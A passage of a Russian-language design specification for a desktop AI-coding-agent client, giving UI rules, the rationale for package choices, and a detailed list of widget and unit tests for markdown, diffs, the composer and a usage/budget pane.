    [`redesign-protocol-pane`](../../../../openspec/changes/archive/2026-12-07-redesign-protocol-pane/design.md), D11).
    Одобрение на Cmd/Ctrl+Enter и Cmd/Ctrl+Backspace снято
    решением пользователя 2026-11-20: ответ получил свои клавиши, отличные от отправки (change
    `fix-approval-focus`, D14).
19. **DSK-19.** Цвета ДОЛЖНЫ браться из `FluentTheme`, `CodeLabTone` и `CodeLabCodeTheme`; литералы цветов
    в виджетах ленты НЕ ДОЛЖНЫ появляться. Обе темы ДОЛЖНЫ давать контраст не ниже 4,5:1.
20. **DSK-20.** Состояние раскрытия и выбор формы diff НЕ ДОЛЖНЫ храниться в kit и в журнале
    сессии: это UI-состояние текущего запуска.
21. **DSK-21.** App НЕ ДОЛЖЕН фильтровать или искать сессии сам: строки результатов строятся
    только из `SessionSearchView` kit (§12.6.12, UX-26); виджеты `codelab_ui` не вызывают `session/list`
    и `_codelab/session/search`.
22. **DSK-22.** Итог прежнего запроса поиска НЕ ДОЛЖЕН показываться после смены текста, даты или
    области (поколение kit, UX-27); при пустом запросе и фильтре `All` сайдбар ДОЛЖЕН совпадать с
    обычным списком сессий.
23. **DSK-23.** Сессия из результата другой папки ДОЛЖНА открываться с `cwd` этой сессии; подсветка
    совпадений ДОЛЖНА различаться не только цветом.
24. **DSK-24.** Переход между экранами ДОЛЖЕН идти только через `NavigationCubit` (A13). Виджеты НЕ
    ДОЛЖНЫ открывать экраны в обход него. Каждый экран таблицы A13 ДОЛЖЕН быть доступен из рабочего
    места одним действием и из палитры; Esc и «Back» ДОЛЖНЫ возвращать к той сессии, с
    которой ушли.
25. **DSK-25.** Модальное окно НЕ ДОЛЖНО открываться поверх другого модального окна. Второй вопрос
    агента и второй запрос разрешения ДОЛЖНЫ ждать в ленте.
26. **DSK-26.** Панель Timeline и действия доски ДОЛЖНЫ появляться только при согласованной
    capability агента (A14, A15). Панель Agents v1 ДОЛЖНА строиться только из структурированных
    данных `_meta.codelab.subagent`, `_meta.codelab.parentToolCallId` и итога (A15, «Панель Agents
    v1»). App НЕ ДОЛЖЕН восстанавливать шаги хода или состояние детей из текста строк `tool_call`
    (заголовок, строка прогресса, отчёт) и НЕ ДОЛЖЕН показывать действие, для которого нет метода
    расширения.
27. **DSK-27.** Транскрипт ребёнка с доски ДОЛЖЕН открываться только для чтения и НЕ ДОЛЖЕН
    попадать в ленту сессии родителя.
28. **DSK-28.** Панель терминала НЕ ДОЛЖНА передавать ввод или вывод терминала агенту, журналу и
    диагностике и ДОЛЖНА при первом открытии за запуск app предупреждать, что команды идут вне
    одобрений агента, а вывод не редактируется (A16, шаг 4). Закрытие вкладки и выход из app
    ДОЛЖНЫ завершать процессы терминала. Закрытие панели Terminal в доке, смена проекта и смена
    сессии НЕ ДОЛЖНЫ завершать процессы и терять вывод вкладок.
29. **DSK-29.** Панели инструментов, кроме Terminal (вкладки проекта, A16, шаг 2), ДОЛЖНЫ показывать данные сессии в фокусе и НЕ ДОЛЖНЫ
    смешивать данные двух сессий split view. Док справа и split view НЕ ДОЛЖНЫ сужать ленту меньше
    560 px: при нехватке ширины док становится выдвижной панелью, а split view недоступен (A13, шаг 6b).

## 12.3.6. Обоснование

* **Свои презентационные модели в `codelab_ui`, а не зависимость от kit.** Сегодня `codelab_ui` зависит
  только от `fluent_ui`, `flutter_bloc` и `freezed_annotation`. Превью и widget-тесты строят
  модели без ядра клиента, и задача 5.9 уже требует маппинга в модели `codelab_ui`. Для markdown
  зеркальных типов нет: строка ответа несёт исходный текст (change `add-desktop-markdown`, D3).
  Вариант «`codelab_ui` зависит от kit» отклонён: ui_kit стал бы
  тянуть доменные типы, а изменение view model kit ломало бы ui_kit.
* **Markdown — пакет `gpt_markdown`, одна строка ленты на ответ** (решение пользователя
  2026-11-11 после прототипа; change [`add-desktop-markdown`](../../../../openspec/changes/archive/2026-11-11-add-desktop-markdown/design.md), D1–D3). Пакет сам
  делит документ на сегменты и перестраивает только хвост, поэтому инкрементальность kit для app
  не нужна; готовы таблицы, задачи, формулы и выделение. Условия: без Material-предка, свои
  `codeBuilder`, `checkboxBuilder`, `imageBuilder`, `inlineLinkBuilder` и тема из `FluentTheme`,
  созданные один раз; импорт пакета — только из `codelab_ui/lib/src/rendering/` (сторож), чтобы
  замена пакета оставалась локальной. Цена — 12 новых пакетов в графе (среди них `material_ui`
  и `cupertino_ui`, импорт которых в наш код запрещён сторожем) и возможное расхождение вида
  ответа с CLI, где разбор свой (change `add-cli-markdown`). Строка ответа не виртуализирует
  длинный ответ внутри себя — при просадке на ответах в сотни блоков вопрос возвращается.
  **Отклонённая альтернатива** — прежняя редакция этого раздела: строка ленты на каждый блок
  markdown, общий AST `MarkdownDocument` из kit (§12.1.4) и свой рендерер блоков в `TextSpan` и
  `Table` на теме Fluent с подсветкой `re_highlight`. Она давала общий разбор с CLI и
  виртуализацию длинных ответов, но требовала нескольких сотен строк разбора и отрисовки своими
  силами.
* **Подсветка — в `codelab_ui`, токены — простые данные.** Подсветка нужна только графическому
  клиенту. Движок — `val_highlight` (BSD-3-Clause, чистый Dart): он уже приходит с
  `gpt_markdown`, второй движок только увеличил бы сборку. Он скрыт за `CodeLabCodeHighlighter`;
  если CLI (§12.2) захочет ту же токенизацию для ANSI, токенизатор переносится в kit без
  изменения API.
* **Пороги.** 960 px — ширина, при которой две колонки по 80 моноширинных символов помещаются
  с полями номеров. 300 строк inline — примерно три экрана: дальше diff мешает читать ленту.
  Лимиты вложений консервативны и меняются константами в одном месте. В OpenSpec change их можно
  уточнить по замерам.
* **Сворачивание мыслей без анимации.** Анимация высоты в середине ленты сдвигает текст, который
  пользователь читает. Резкое сворачивание после конца стрима плюс правило «ручной выбор
  побеждает» предсказуемее.

**Новые зависимости** (каждая требует решения в OpenSpec change; AGENTS.md §4):

| Пакет | Куда | Зачем | Почему не существующее |
|---|---|---|---|
| `gpt_markdown` (≥ 1.4.1 < 1.5.0) | `codelab_ui` (`lib/src/rendering/`) | разбор и отрисовка markdown ответа со стримингом (кеш сегментов), таблицы, задачи, формулы; решение пользователя 2026-11-11, change `add-desktop-markdown` | своего разбора в проекте нет; свой разбор и отрисовка (прежняя редакция) отклонены после прототипа; `flutter_markdown` прекращён |
| `val_highlight` | `codelab_ui` (`lib/src/rendering/`) | токенизация кода, чистый Dart, работает в фоновый isolate (`Isolate.spawn` с `kill` по таймауту 5 с) | приходит с `gpt_markdown`; `re_highlight` (прежний выбор) стал бы вторым движком |
| `desktop_drop` | app (`core/platform`, адаптер `OsDropRegion`) | приём файлов, перетаскиваемых из ОС, на macOS, Windows, Linux; решение принято change `add-empty-project-screen` (D3) для экрана без проекта, D-12 переиспользует адаптер для вложений композера | Flutter не даёт drop внешних файлов на десктопе; `file_selector` покрывает только диалог |
| `pasteboard` | app (`core/platform`) | изображения и файлы из системного буфера | `Clipboard` Flutter читает только текст |
| `url_launcher` | app (`core/platform`) | открытие http/https/mailto по клику; принят change `add-desktop-markdown` | вызов `open`/`xdg-open` через процесс разносит проверки платформ по коду (AGENTS.md §11) |

Для каждого пакета перед добавлением нужно проверить: лицензию (политика §7а), активность
сопровождения, поддержку целевых платформ и отсутствие нативной сборки, ломающей текущий CI
macOS. Для `gpt_markdown`, `val_highlight` и `url_launcher` проверка — задача 1.1 change
`add-desktop-markdown` (лицензии транзитивных пакетов, шрифты JetBrains Mono и Latin Modern в
`THIRD_PARTY_NOTICES.md`). Для `desktop_drop` решение принял change
[`add-empty-project-screen`](../../../../openspec/changes/archive/2026-11-22-add-empty-project-screen/design.md) (D3):
импорт только в адаптере `OsDropRegion` (`apps/codelab_desktop/lib/core/platform/`), проверка —
его задача 1.1, итог — §20и `technology-stack.md`; D-12 переиспользует этот адаптер, а не
добавляет второй (`platform-integration.md` §37а). `pasteboard` остаётся до D-12.

## 12.3.7. Как проверить

**Widget-тесты `codelab_ui`** (`packages/flutter/codelab_ui/test/`). Для производительности проверяются
счётчики работы, а не время. Виджеты ведут debug-счётчики `CodeLabMarkdownStats.codeBlockBuilds`,
`headingBuilds`, `highlightRuns` и `highlightSyncRuns`; их значения учитываются только в `assert`.
Тесты markdown перехватывают сеть (`HttpOverrides`): любой запрос до клика — провал. Полный список
сценариев — `specs/agent-workbench-ui/spec.md` change `add-desktop-markdown`.

| Файл: тест | Цель |
|---|---|
| `acp_markdown_test.dart: renders headings lists tables quotes and inline code` | D-06 |
| `acp_markdown_test.dart: code block shows language and copy puts raw code into clipboard`; `two identical code blocks get different copy keys …`; `a code block inside a quote gets its own unique copy key`; `a rebuilt code block keeps its copy key` | D-06 |
| `acp_markdown_test.dart: streaming 200 chunks builds each closed block once` (и вариант на 48 КБ; `codeBlockBuilds`, `headingBuilds`); `rebuilding the transcript with the same theme does not …` | D-06, DSK-3 |
| `acp_markdown_test.dart: unclosed fence in tail renders plain and highlights after close`; `unclosed fence is plain and is highlighted once after close` | DSK-6 |
| `acp_markdown_test.dart: small closed block is highlighted in the first build`; `large code block is highlighted off the UI isolate` (`highlightSyncRuns == 0`); `a background result after unmount is not applied`; `a background result for an old code is not applied …`; `code over 5000 lines is shown whole and never highlighted`; `unknown language and no language stay plain`; `the dark theme uses the dark palette` | D-06, DSK-5, DSK-19 |
| `acp_markdown_test.dart: html is shown as text and makes no network requests`; `dollar is not a formula and backslash parentheses are …`; `thoughts are shown without markdown …` | D-06 |
| `acp_markdown_test.dart: right click offers Copy and Select all in Fluent`; `Cmd or Ctrl+C copies the selection without the language label`; `the context menu stays inside the window near the bottom right corner`; `the answer is not a Tab stop` | D-06 (D8) |
| `acp_markdown_test.dart: deeply nested quotes and lists fall back to plain text` и остальные тесты предела глубины (`nesting at the threshold …`, `nesting guard …`, `indentation after quote and list markers counts as nesting`, `an ordinary technical answer stays markdown`) | D14 |
| `acp_markdown_test.dart: links are inert plain text until the app enables them`; `escapeForDisplay shows control and direction characters as escapes`; `image placeholder escapes control and direction characters`; `markdown images are placeholders and make no network …` (итерация 4 добавит `link tap calls onOpenLink and non-http schemes are not tappable` и загрузку по клику) | DSK-7, VIEW-12 |
| `rendering/code_highlighter_test.dart`: `up to 300 lines and 16 KiB is tokenized synchronously`, `over 300 lines or 16 KiB goes to the background`, `up to 5000 lines and 256 KiB still goes to the background`, `over 5000 lines or 256 KiB is not highlighted at all`, `known languages and aliases are supported, case-insensitively`, `unknown, empty and text languages give no tokens …`, `classifies Dart tokens by offsets into the code`, `the background run returns the same tokens as the sync run`, `a repeated request does not tokenize again`, `the 257th distinct block evicts the least recently used one`, `gives no tokens and reports without the code text`, `every token class has contrast of at least 4.5:1 …`, `the dark palette differs from the light one`, `a palette registered in FluentThemeData.extensions wins` | D-06, DSK-5, DSK-19 |
| `acp_diff_view_test.dart: unified below 960 px and side-by-side at 960 px or wider` | D-07, DSK-8 |
| `acp_diff_view_test.dart: diff over 300 lines is collapsed and opens full viewer` | D-07, DSK-8 |
| `acp_diff_view_test.dart: summary normal verbose view modes show line, preview, full` | D-07 |
| `acp_diff_view_test.dart: added and removed lines have sign gutter and semantic labels` | DSK-9 |
| `acp_diff_view_test.dart: created, deleted, binary, tooLarge and budgetExceeded diffs are labelled` | D-07 |
| `acp_thought_block_test.dart: expanded while streaming and collapsed after stream end` | D-08, DSK-10 |
| `acp_thought_block_test.dart: user toggle wins over auto collapse and survives scrolling off screen` | D-08, DSK-10 |
| `acp_thought_block_test.dart: visually distinct from agent answer and excluded from copy` | D-08 |
| `acp_thought_block_test.dart: thought text is shown as is without markdown parsing` | D-08 |
| `acp_thought_block_test.dart: Enter and Space toggle with expanded semantics` | A9 |
| `codelab_session_status_bar_test.dart: unknown usage: «usage: —» with a hint and no other segments`; `unknown price: «—» with the hint «price unknown», not $0` | D-09, DSK-11 |
| `codelab_session_status_bar_test.dart: the tone of a segment comes from the data, not from the label`; пороги 80 и 95 % — `apps/codelab_desktop/test/features/workbench/application/usage_status_mapper_test.dart` (группа `context`) | D-09 |
| `codelab_session_status_bar_test.dart`, группа `onTap (D6)`: `a click on the row calls onTap`; `the gap between segments is part of the row too`; `a click on a segment also calls onTap and keeps its tooltip`; `the row shows the hand cursor`; `Enter and Space on the focused row call onTap`; `without onTap the row is not clickable: no hand cursor and no focus stop` | D-09 (A7, A17; R9 change `add-desktop-usage-pane`) |
| `codelab_usage_pane_test.dart: shows the header, the ledger status and the four cards as ready strings`; `the tone of a card comes from the data: a toned value is a badge, a neutral one is plain text`; `a card without a second line shows no empty line` | D-09 (A17 п. 3) |
| `codelab_usage_pane_test.dart: turns keep the order of the data; the running mark and the dashes are shown as given`; `a turn expands to its steps on tap and collapses on the second tap`; `the subagents line of an expanded turn goes after its steps (D2 item 4)`; `the model of a step is the tooltip of its row`; `a turn without steps does not expand`; `models are numbered by position and carry the group note` | D-09 (A17 п. 3) |
| `codelab_usage_pane_test.dart: without a ledger yet an indicator replaces the tables`; `refreshing keeps the old tables and shows the indicator in the header`; `no indicator when the journal is idle of work`; `a failure note shows the text and Retry, and the hint is its tooltip`; `the no-history note has no Retry action` | D-09, DSK-11 (A17 пп. 2–3) |
| `codelab_usage_pane_test.dart: Rebuild from log and Export CSV report taps`; `a button without a callback is disabled, not hidden`; `buttons the data does not offer are absent` | D-09 (A17 пп. 3, 7) |
| `codelab_usage_pane_test.dart`, группа `числа в столбцах не обрезаются на ширине дока`: `значения целиком, без overflow, подпись переносится`; `столбцы Input/Output/Cost выровнены между строками и шапкой` | D-09 (A17 п. 3; D16 change `add-desktop-usage-pane`) |
| `acp_prompt_composer_test.dart: chips render delivery and warnings and remove by button and Delete` | D-12 |
| `acp_prompt_composer_test.dart: Cmd+Backspace still rejects approval and does not remove chip` | DSK-18 |
| `acp_transcript_panel_test.dart: pending approval auto-scroll unchanged with row model` | DSK-17 |
| `acp_transcript_panel_test.dart: inserting rows above keeps state of rows below` | DSK-4 |
| `acp_session_search_test.dart: highlights terms with bold and selection, shows snippets and titles-only caption` (после MVP) | D-17, DSK-23 |
| `acp_session_search_test.dart: Esc clears focused field and empty field returns focus` (после MVP) | D-17, DSK-18 |
| `acp_turn_timeline_test.dart: step rows show model tokens time and context, expanding a step lists its tool calls` (после MVP) | D-22 |
| `acp_task_board_test.dart: subagent and job rows render snapshot fields, needs-you mark and no Message button without method` (после MVP) | D-25, DSK-26 |
| существующие `codelab_organisms_test.dart`, `codelab_molecules_test.dart`, `codelab_previews_test.dart` | DSK-17 |

**Unit-тесты app** (`apps/codelab_desktop/test/features/workbench/application/`,
`apps/codelab_desktop/test/core/platform/`):

* `ui_mappers_transcript_test.dart: unchanged kit items map to identical rows` (DSK-4);
* `ui_mappers_test.dart`: ответ агента — одна строка с `streaming` у последнего ответа идущего
  хода, огороженный ответ — без `unfenceSingleBlock` (change `add-desktop-markdown`, D3, D11);
* `link_policy_test.dart`: таблица схем ссылок и изображений; `external_link_opener_test.dart` и
  тест `CodeLabShellCubit.openExternalLink` — повторная проверка схемы, журнал без query (D5, D6);
* `ui_mappers_transcript_test.dart: spill marker becomes copyable path and is never opened`;
* `composer_cubit_test.dart: chip view equals plan used by send and is recomputed when promptCapabilities change` (DSK-12);
* `composer_cubit_test.dart: limits reject eleventh attachment and oversize pasted image` (DSK-14);
* `session_search_cubit_test.dart` (после MVP, D-17): ввод склеивается 250 мс; `inactive` при пустом
  тексте и `All`; смена текста отбрасывает итог прежнего поколения; `close()` закрывает
  `SessionSearch` (DSK-21, DSK-22);
* `navigation_cubit_test.dart` (A13; переходы workbench ↔ настройки — change `add-app-settings-shell`, остальное — `add-app-navigation-shell`): каждый `AppDestination` достижим из рабочего места одним
  переходом; Esc и «Back» возвращают к исходной сессии; второй запрос модального окна
  при открытом первом ставится в очередь (DSK-24, DSK-25);
* `command_palette_cubit_test.dart` (R-20): группы и метки источника команд; «Go to» вызывает тот
  же переход, что и сайдбар; `/compact` и `/plan` выполняются, остальные команды агента уходят
  `session/prompt`;
* `composer_cubit_test.dart: oversize file is downgraded to link and keeps warnings` (DSK-15);
* `composer_cubit_test.dart: outside cwd attachment asks confirmation and cancel keeps draft` (DSK-15);
* `composer_cubit_test.dart: queued prompt keeps attachments after text edit` (R-18);
* `attachment_intake_test.dart: symlink is resolved to realpath, directory and unreadable file are rejected`.

Панель Usage (A17, D-09; change `add-desktop-usage-pane`, задачи 1.4 и 1.6) —
`apps/codelab_desktop/test/features/usage/`:

| Файл: тест | Цель |
|---|---|
| `application/usage_pane_data_test.dart`, группа `доступность панели (D10, Q7)`: `журнал объявлен — панель доступна независимо от usage`; `только usage (awaiting или reported) — доступна`; `ни usage, ни журнала — недоступна; без сессии — недоступна`; `недоступная панель — пустые данные` | A17 п. 2 |
| `usage_pane_data_test.dart`, группы `карточки из журнала (D2 п. 2, Q8)`, `Cost и неполнота (…)`, `Тон карточек: «немая» карточка не жёлтая (D2 п. 2)`: `Input — input + cacheRead + cacheWrite, вторая строка — кэш`; `Turns · steps — ходы · шаги и среднее в целых десятых`; `среднее: половина вверх, десятые считаются в целых`; `noUsage: «~» перед стоимостью и текст причины`; `цена неизвестна: «—» и price unknown, не $0`; `«~» перед токенами при noUsage и beforeLoad, но не при noPrice`; `Cost со значением «—» не approximate, со значением — approximate`; `Input и Output со значением «—» не approximate` | A17 п. 3, DSK-11 |
| `usage_pane_data_test.dart`, группы `«Per turn» (D2 п. 4)`, `Неизвестное — «—», не 0 (…)`, `«Per model» (D2 п. 5, Q9)`: `ходы идут от нового к старому`; `подпись N · “title”, без title — N`; `у хода с субагентами — строка subagents · N runs`; `ход без usage — «—» в Input, Output и Cost`; `«0» и «$0.00» не встречаются там, где значение неизвестно`; `группы Subagents и Summaries — строками после моделей` | A17 п. 3, DSK-11 |
| `usage_pane_data_test.dart`, группы `строка состояния журнала (Q3)`, `состояния журнала (D2 п. 6)`, `агент без журнала, но с usage (…)`: `rebuilt с причиной и числом записей`; `loading с прежним журналом: прежние данные, Export есть, Rebuild недоступен`; `failed: заметка, код ошибки в подсказке, прежний журнал сохранён`; `таблиц, Export CSV и Rebuild нет, есть заметка noLedger` | A17 пп. 2–3 |
| `application/usage_step_label_test.dart`: `шаг с одним вызовом: метка и деталь строки ленты`; `шаг с тремя вызовами: подпись первого найденного и суффикс +2`; `шаг без вызовов — reply`; `вызовы не найдены в транскрипте — N tool calls`; `вызов потомка не ищется на вложенном уровне: вызов только корня`; `первый вызов шага не найден, найден второй: подпись второго` | A17 п. 5 |
| `application/ledger_refresh_test.dart`, группа `ledgerRefreshNeeded (D3)`: `панель не показана — не нужен`; `во время хода (running, cancelling) — не нужен`; `loaded с seq меньше lastSeq — нужен; с равным и большим — нет`; `loading, failed и unavailable автоматически не повторяются`; `для значения lastSeq запрос уже уходил — не нужен` | A17 п. 4 |
| `ledger_refresh_test.dart`, группа `ActiveSessionCubit владеет обновлением журнала (D1, D3)`: `показ панели запускает один запрос без rebuild`; `журнал загружен (seq 7), ход идёт и завершается: ровно один запрос после перехода в idle, …`; `журнал не догоняет снимки: второй запрос для того же lastSeq не уходит, …`; `сбой загрузки не повторяется автоматически`; `переподключение сбрасывает журнал в idle: ровно один новый автозапрос при том же lastSeq (D3)`; `смена сессии в фокусе: данные панели — сессии B, запрос уходит для B, поздняя ревизия A ничего не меняет` | A17 п. 4, §9 `AGENTS.md` |
| `application/usage_csv_test.dart`, группы `формат (D5, Q2)`, `строки и их порядок`: `первая строка — заголовок, перевод строки — CRLF, без BOM`; `хронологический порядок: turn, его steps и subagents, затем model, группы сессии, total`; `точные числа и деньги: 184200, 0.000041, USD, noUsage`; `неизвестная цена — пустые cost и currency, а не 0`; `причины partial — через «;» в порядке noUsage, noPrice, beforeLoad` | A17 п. 7 |
| `usage_csv_test.dart`, группы `кавычки и защита от формул (D5)`, `«немая» строка без usage (D5, DSK-11)`: `запятая и кавычка: поле в кавычках, кавычка удваивается`; `одиночный CR внутри значения: поле в кавычках`; `формула: префикс ' и затем обычное квотирование`; `модель агента с формулой тоже защищена`; `числа префикса не получают`; `шаг без usage при цене 0: токены, cost и currency пустые, как «—» в панели` | A17 п. 7, DSK-11 |
| `presentation/usage_pane_test.dart`, группа `доступность и клик по строке статуса (D6, D10)`: `«Агент без usage»: …, сохранённая раскладка не меняется`; `«Строка без данных некликабельна»: …`; `«Клик открывает панель Usage»: док показывает вкладку активной, повторный клик её не закрывает`; `пункт палитры Usage (/usage-pane) стоит рядом с командой агента /usage и открывает панель`; `панель только с usage без журнала доступна и в палитре есть` | A7, A17 п. 2 |
| `usage_pane_test.dart`, группа `слот дока (D1, D3)`: `«Панель с журналом»: открытие даёт один запрос журнала без rebuild, …`; `«Rebuild from log»: запрос с rebuild: true, строка состояния обновляется`; `«Сбой загрузки журнала»: заметка и Retry, …, Retry шлёт один`; `«Агент без журнала»: …`; `закрытая панель журнал не запрашивает` | A17 пп. 1–4 |
| `usage_pane_test.dart`, группа `экспорт CSV (D5; «Отказ в диалоге»)`: `сохранено: порт получил CSV с заголовком и предложенное имя codelab-usage-<sessionId>-<дата>.csv, заметки нет`; `отказ в диалоге: ни файла, ни заметки`; `сбой записи: заметка Couldn't save the file.` (двойник порта — `test/support/fake_usage_csv_saver.dart`) | A17 п. 7 |

| `application/usage_budget_test.dart`, группы `строки по присутствующим подполям (D9)`, `подписи строк (D9, «Прогресс во время хода»)`, `Cost без израсходованной суммы (R8, «Цена неизвестна»)`: `все четыре: порядок Steps, Tokens, Cost, Time`; `Time есть, только если есть duration`; `Steps 3 / 50, Tokens 92.0k / 200.0k, Cost $0.41 / $0.50, Time 3:00 / 10:00`; `Cost в другой валюте печатает kit`; `подсказка Tokens называет правило input + output, including subagents (R2)`; `подпись — / $0.50, не $0.00 / $0.50`; `пояснение not checked: price unknown`; `без тона и с пустой полосой` | A17 п. 6 |
| `usage_budget_test.dart`, группы `тон по доле в целых (D9)`, `заполнение полосы и больше 100 %`, `formatUsageDuration: m:ss и h:mm:ss, секунды вниз`: `граница без double: 79999 из 100000 — нейтральный, 80000 — warning`; `числа около 2^62 с провода: тон без переполнения умножения`; `граница warning равна ceil(4·L/5) на малых лимитах`; `больше 100 %: полоса не больше 1, подпись с настоящими числами`; `лимит 0: полоса полная, danger, деления на ноль нет`; `от часа — h:mm:ss`; `отрицательное значение считается нулём` | A17 п. 6 |
| `usage_budget_test.dart`, группы `заголовок This turn / Last turn (Q11 (а))`, `признак тика (D9)`, `Time на момент now (D9, «Время между снимками», R3)`: `running с итоговым бюджетом прошлого хода — Last turn с его числами, без тика («Начало нового хода»)`; `первый step нового хода (ended ложен) переключает на This turn и включает тик`; `ожидающее одобрение отключает тик`; `итоговый бюджет — без тика`; `running без одобрений: usedMs + (now − receivedAt)`; `usedMs около 2^63−1: сложение насыщается, не уходит в минус`; `отрицательная разность (часы позади часов kit) считается нулём` | A17 п. 6, R3 |
| `usage_budget_test.dart`, группы `блок без журнала и без бюджета (D10, «Без лимитов»)`, `ActiveSessionCubit: ключ кэша данных панели (D1, D9)`: `агент без журнала: панель доступна, блок есть из usage`; `без budget блока нет`; `смена статуса без новой ревизии usage меняет заголовок и тик`; `появление и снятие ожидающего одобрения меняют признак тика` | A17 пп. 2, 6 |
| `presentation/usage_budget_tick_test.dart` (`WorkbenchUsagePane(clock:)`, часы виджета от `receivedAt` kit со сдвигом): `«Время идёт между шагами»: … Time обновляется раз в секунду`; `панель скрыта: часов не спрашивают, таймера нет`; `скрытая панель при показе снова тикает`; `«Таймер только при показанной панели»: конец хода отменяет таймер`; `ожидающее одобрение останавливает тик, Time остаётся 3:00 / 10:00`; `без duration в бюджете таймера нет`; `«Начало нового хода»: до первого step нового хода блок Last turn с итогом прошлого и без тика; первый step включает This turn и тик`; `без бюджета блока и таймера нет` | A17 п. 6, `AGENTS.md` §12 |
| `packages/flutter/codelab_ui/test/codelab_usage_pane_test.dart`, группа `Turn budget`: `показывает заголовок, подписи строк и пояснение из данных`; `строки только по присутствующим подполям, в порядке данных`; `блок стоит между карточками и Per turn`; `больше 100 %: полоса не шире дорожки, подпись — как пришла`; `тон из данных: warning и danger — плашка того же тона, нейтральная строка — без плашки`; `подсказка строки Tokens — в Tooltip`; `Cost без израсходованной суммы: подпись и пояснение строки приходят готовыми и без тона`; `смена данных (тик времени) обновляет подпись без смены остальных строк` | A17 п. 6 |
| `application/usage_pane_data_test.dart`, группа `источник карточек: свежий из двух (D1, Q1 (в))` (change `fix-usage-pane-live-cards`, задача 1.3): `ledger.seq равен usage.lastSeq — журнал`; `ledger.seq больше usage.lastSeq — журнал`; `ledger.seq меньше usage.lastSeq — живые снимки («Карточки во время хода»)`; `таблицы остаются на журнале, даже когда карточки — из снимков`; `«Карточки во время хода»: журнал seq 0 без шагов, снимок step с seq 1 — Cost $0.00038, Turns · steps 1 · 1, без price unknown`; `без usage.session карточки — из журнала, каким бы старым он ни был`; `«Карточки после ответа журнала»: loading с прежним журналом seq 0 при lastSeq 3 — снимок, …`; `«Карточки после ответа журнала»: журнал с seq 3 при lastSeq 3 — total журнала`; `loading с прежним журналом, который свеж (Rebuild при seq == lastSeq) — журнал`; `«Журнал отстал после сбоя»: failed с прежним журналом seq 5 при lastSeq 9 — usage.session, таблицы — прежний журнал, заметка`; `failed со свежим прежним журналом — журнал`; `журнала для показа нет (idle, loading без прежнего, failed без прежнего) — карточки из снимков`; `ни журнала, ни снимков — карточек нет`; `в одной карточке числа одного агрегата: …`; `Cost из снимка с причиной неполноты — «~» и тон по правилу агрегата, а не журнала` | A17 п. 3 |
| `usage_pane_data_test.dart`, группы `Turns · steps из снимка (D2; «Агент без журнала»)`, `Cost пустой сессии (D8, Q6 (а); «Пустая сессия»)` (задача 1.3): `turns 2 и steps 5 — 2 · 5 и avg 2.5 steps per turn`; `среднее — в целых десятых, половина вверх (как у журнала)`; `без turns в снимке — только шаги и без среднего`; `turns 0 — ходы показаны, среднего нет`; `агрегат без шагов, токены нули, без cost и partial: — и no usage yet, без тона`; `price unknown и $0.00 у пустой сессии не показываются`; `Input, Output и Turns · steps пустой сессии — известные нули`; `нулевые шаги с причиной noUsage — прежнее правило: — и текст причины`; `нулевые шаги, но токены ненулевые — прежнее правило price unknown`; `нулевые шаги, токены нули, но reasoning > 0 — price unknown, не no usage yet`; `шаги есть, токены нули, цены нет — price unknown, не no usage yet`; `известная стоимость пустого по токенам агрегата показывается как есть` | A17 п. 3, DSK-11 |
| `usage_pane_data_test.dart`, группа `строка состояния и подсказка (D7, Q5 (а); «Журнал пересобран после хода», «Rebuild from log»)` (задача 1.3): `rebuilt со stale — как upToDate, причина в подсказке`; `rebuilt с missing — как upToDate, причина в подсказке`; `stale без числа записей — строка без хвоста, подсказка есть`; `rebuilt с invalid и explicit — видны, без подсказки`; `rebuilt с незнакомой причиной или без неё — как invalid, без подсказки`; `upToDate, inMemory, notSaved и отсутствие статуса — без подсказки`; `подсказка не мешает прежним текстам: upToDate, inMemory, notSaved`; `журнала для показа нет — ни строки, ни подсказки`; `прежний журнал при loading сохраняет строку и подсказку` | A17 п. 3 |
| `packages/flutter/codelab_ui/test/codelab_usage_pane_test.dart`, группа `подсказка строки состояния журнала (D7)` (задача 1.3): `statusHint — Tooltip строки состояния, текст строки прежний`; `без statusHint у строки состояния нет Tooltip`; `строка состояния с управляющим и bidi символом экранируется`; `подсказка проходит escapeForDisplay: причина — строка агента, управляющие символы не доходят до экрана`; `подсказка с bidi-символом U+202E экранируется в Tooltip.message` | A17 п. 3 |
| `presentation/usage_pane_test.dart`, группа `слот дока (D1, D3)` (задача 1.3): `«Журнал пересобран после хода»: stale — Ledger: up to date, причина в подсказке; invalid — строка rebuilt from journal, без подсказки`; `«Карточки во время хода»: снимок поднял lastSeq выше журнала — карточки из снимка, таблица остаётся на журнале` | A17 пп. 3–4 |
| `application/usage_budget_test.dart`, группа `признак тика (D9)` (change `fix-usage-pane-live-cards`, задача 2.5): `cancelling без ожиданий — тик есть: цикл считает время до TurnEnded (D4, «Отмена хода»)`; `cancelling с ожидающим одобрением корня — без тика`; `cancelling с итоговым бюджетом — без тика`; `ожидающее одобрение потомка тик не останавливает (Q4 (а))`; `решённое ожидание корня тик не останавливает`; `ожидающее одобрение корня среди решённых останавливает тик`; `idle и failed — без тика`. Группа `Time на момент now (…)`: `«Отмена хода»: cancelling — время идёт, 3:07, а не 3:00`; `«Отмена хода»: после снимка turn — его usedMs без добавки, заголовок Last turn` | A17 п. 6 |
| `usage_budget_test.dart`, группа `Time и ожидания одобрений корня (D4, Q2 (б), Q4 (а))` (задача 2.5): `«Время идёт между шагами»: без ожиданий — usedMs + (now − receivedAt)`; `«Одобрение не откатывает время»: ожидание с T+2 с — до запроса 0:05, во время ожидания стоит на 0:05, не возвращается к 0:03`; `«Одобрение не откатывает время»: после ответа в T+62 с через 3 с Time — 0:08, а не 1:08`; `ожидания не по порядку requestedAt: …`; `Time не убывает на всём пути: тик, ожидание, ответ, тик`; `ожидающее и тут же решённое: …`; `«Два одобрения одновременно»: T+1 с и T+2 с, оба решены в T+61 с, сейчас T+64 с — 0:04, ожидание вычтено один раз`; `два одобрения, одно уже решено, другое ждёт: объединение до now`; `пересекающиеся интервалы вычитаются объединением: [1,10] и [5,20] дают 19 с, а не 24`; `непересекающиеся интервалы суммируются: [1,3] и [10,14] — 6 с`; `«Одобрение субагента»: approvalWaits пуст, ожидает только потомок — 3:05 и тик`; `одобрение потомка при ожидании корня: вычитается только корень`; `ожидание, начатое до receivedAt, учитывается только после него: [T−10 с, T+3 с] вычитает 3 с`; `ожидание целиком до receivedAt не вычитается`; `открытое ожидание, начатое до receivedAt, замораживает Time на usedMs`; `часы позади receivedAt: …`; `ожидание не может увести Time ниже usedMs`; `насыщение: usedMs около 2^63−1 и ожидание — не уходит в минус`; `итоговый бюджет и свободная сессия: ожидания не влияют, Time — usedMs`; `«Отмена хода»: cancelling с ожидающим 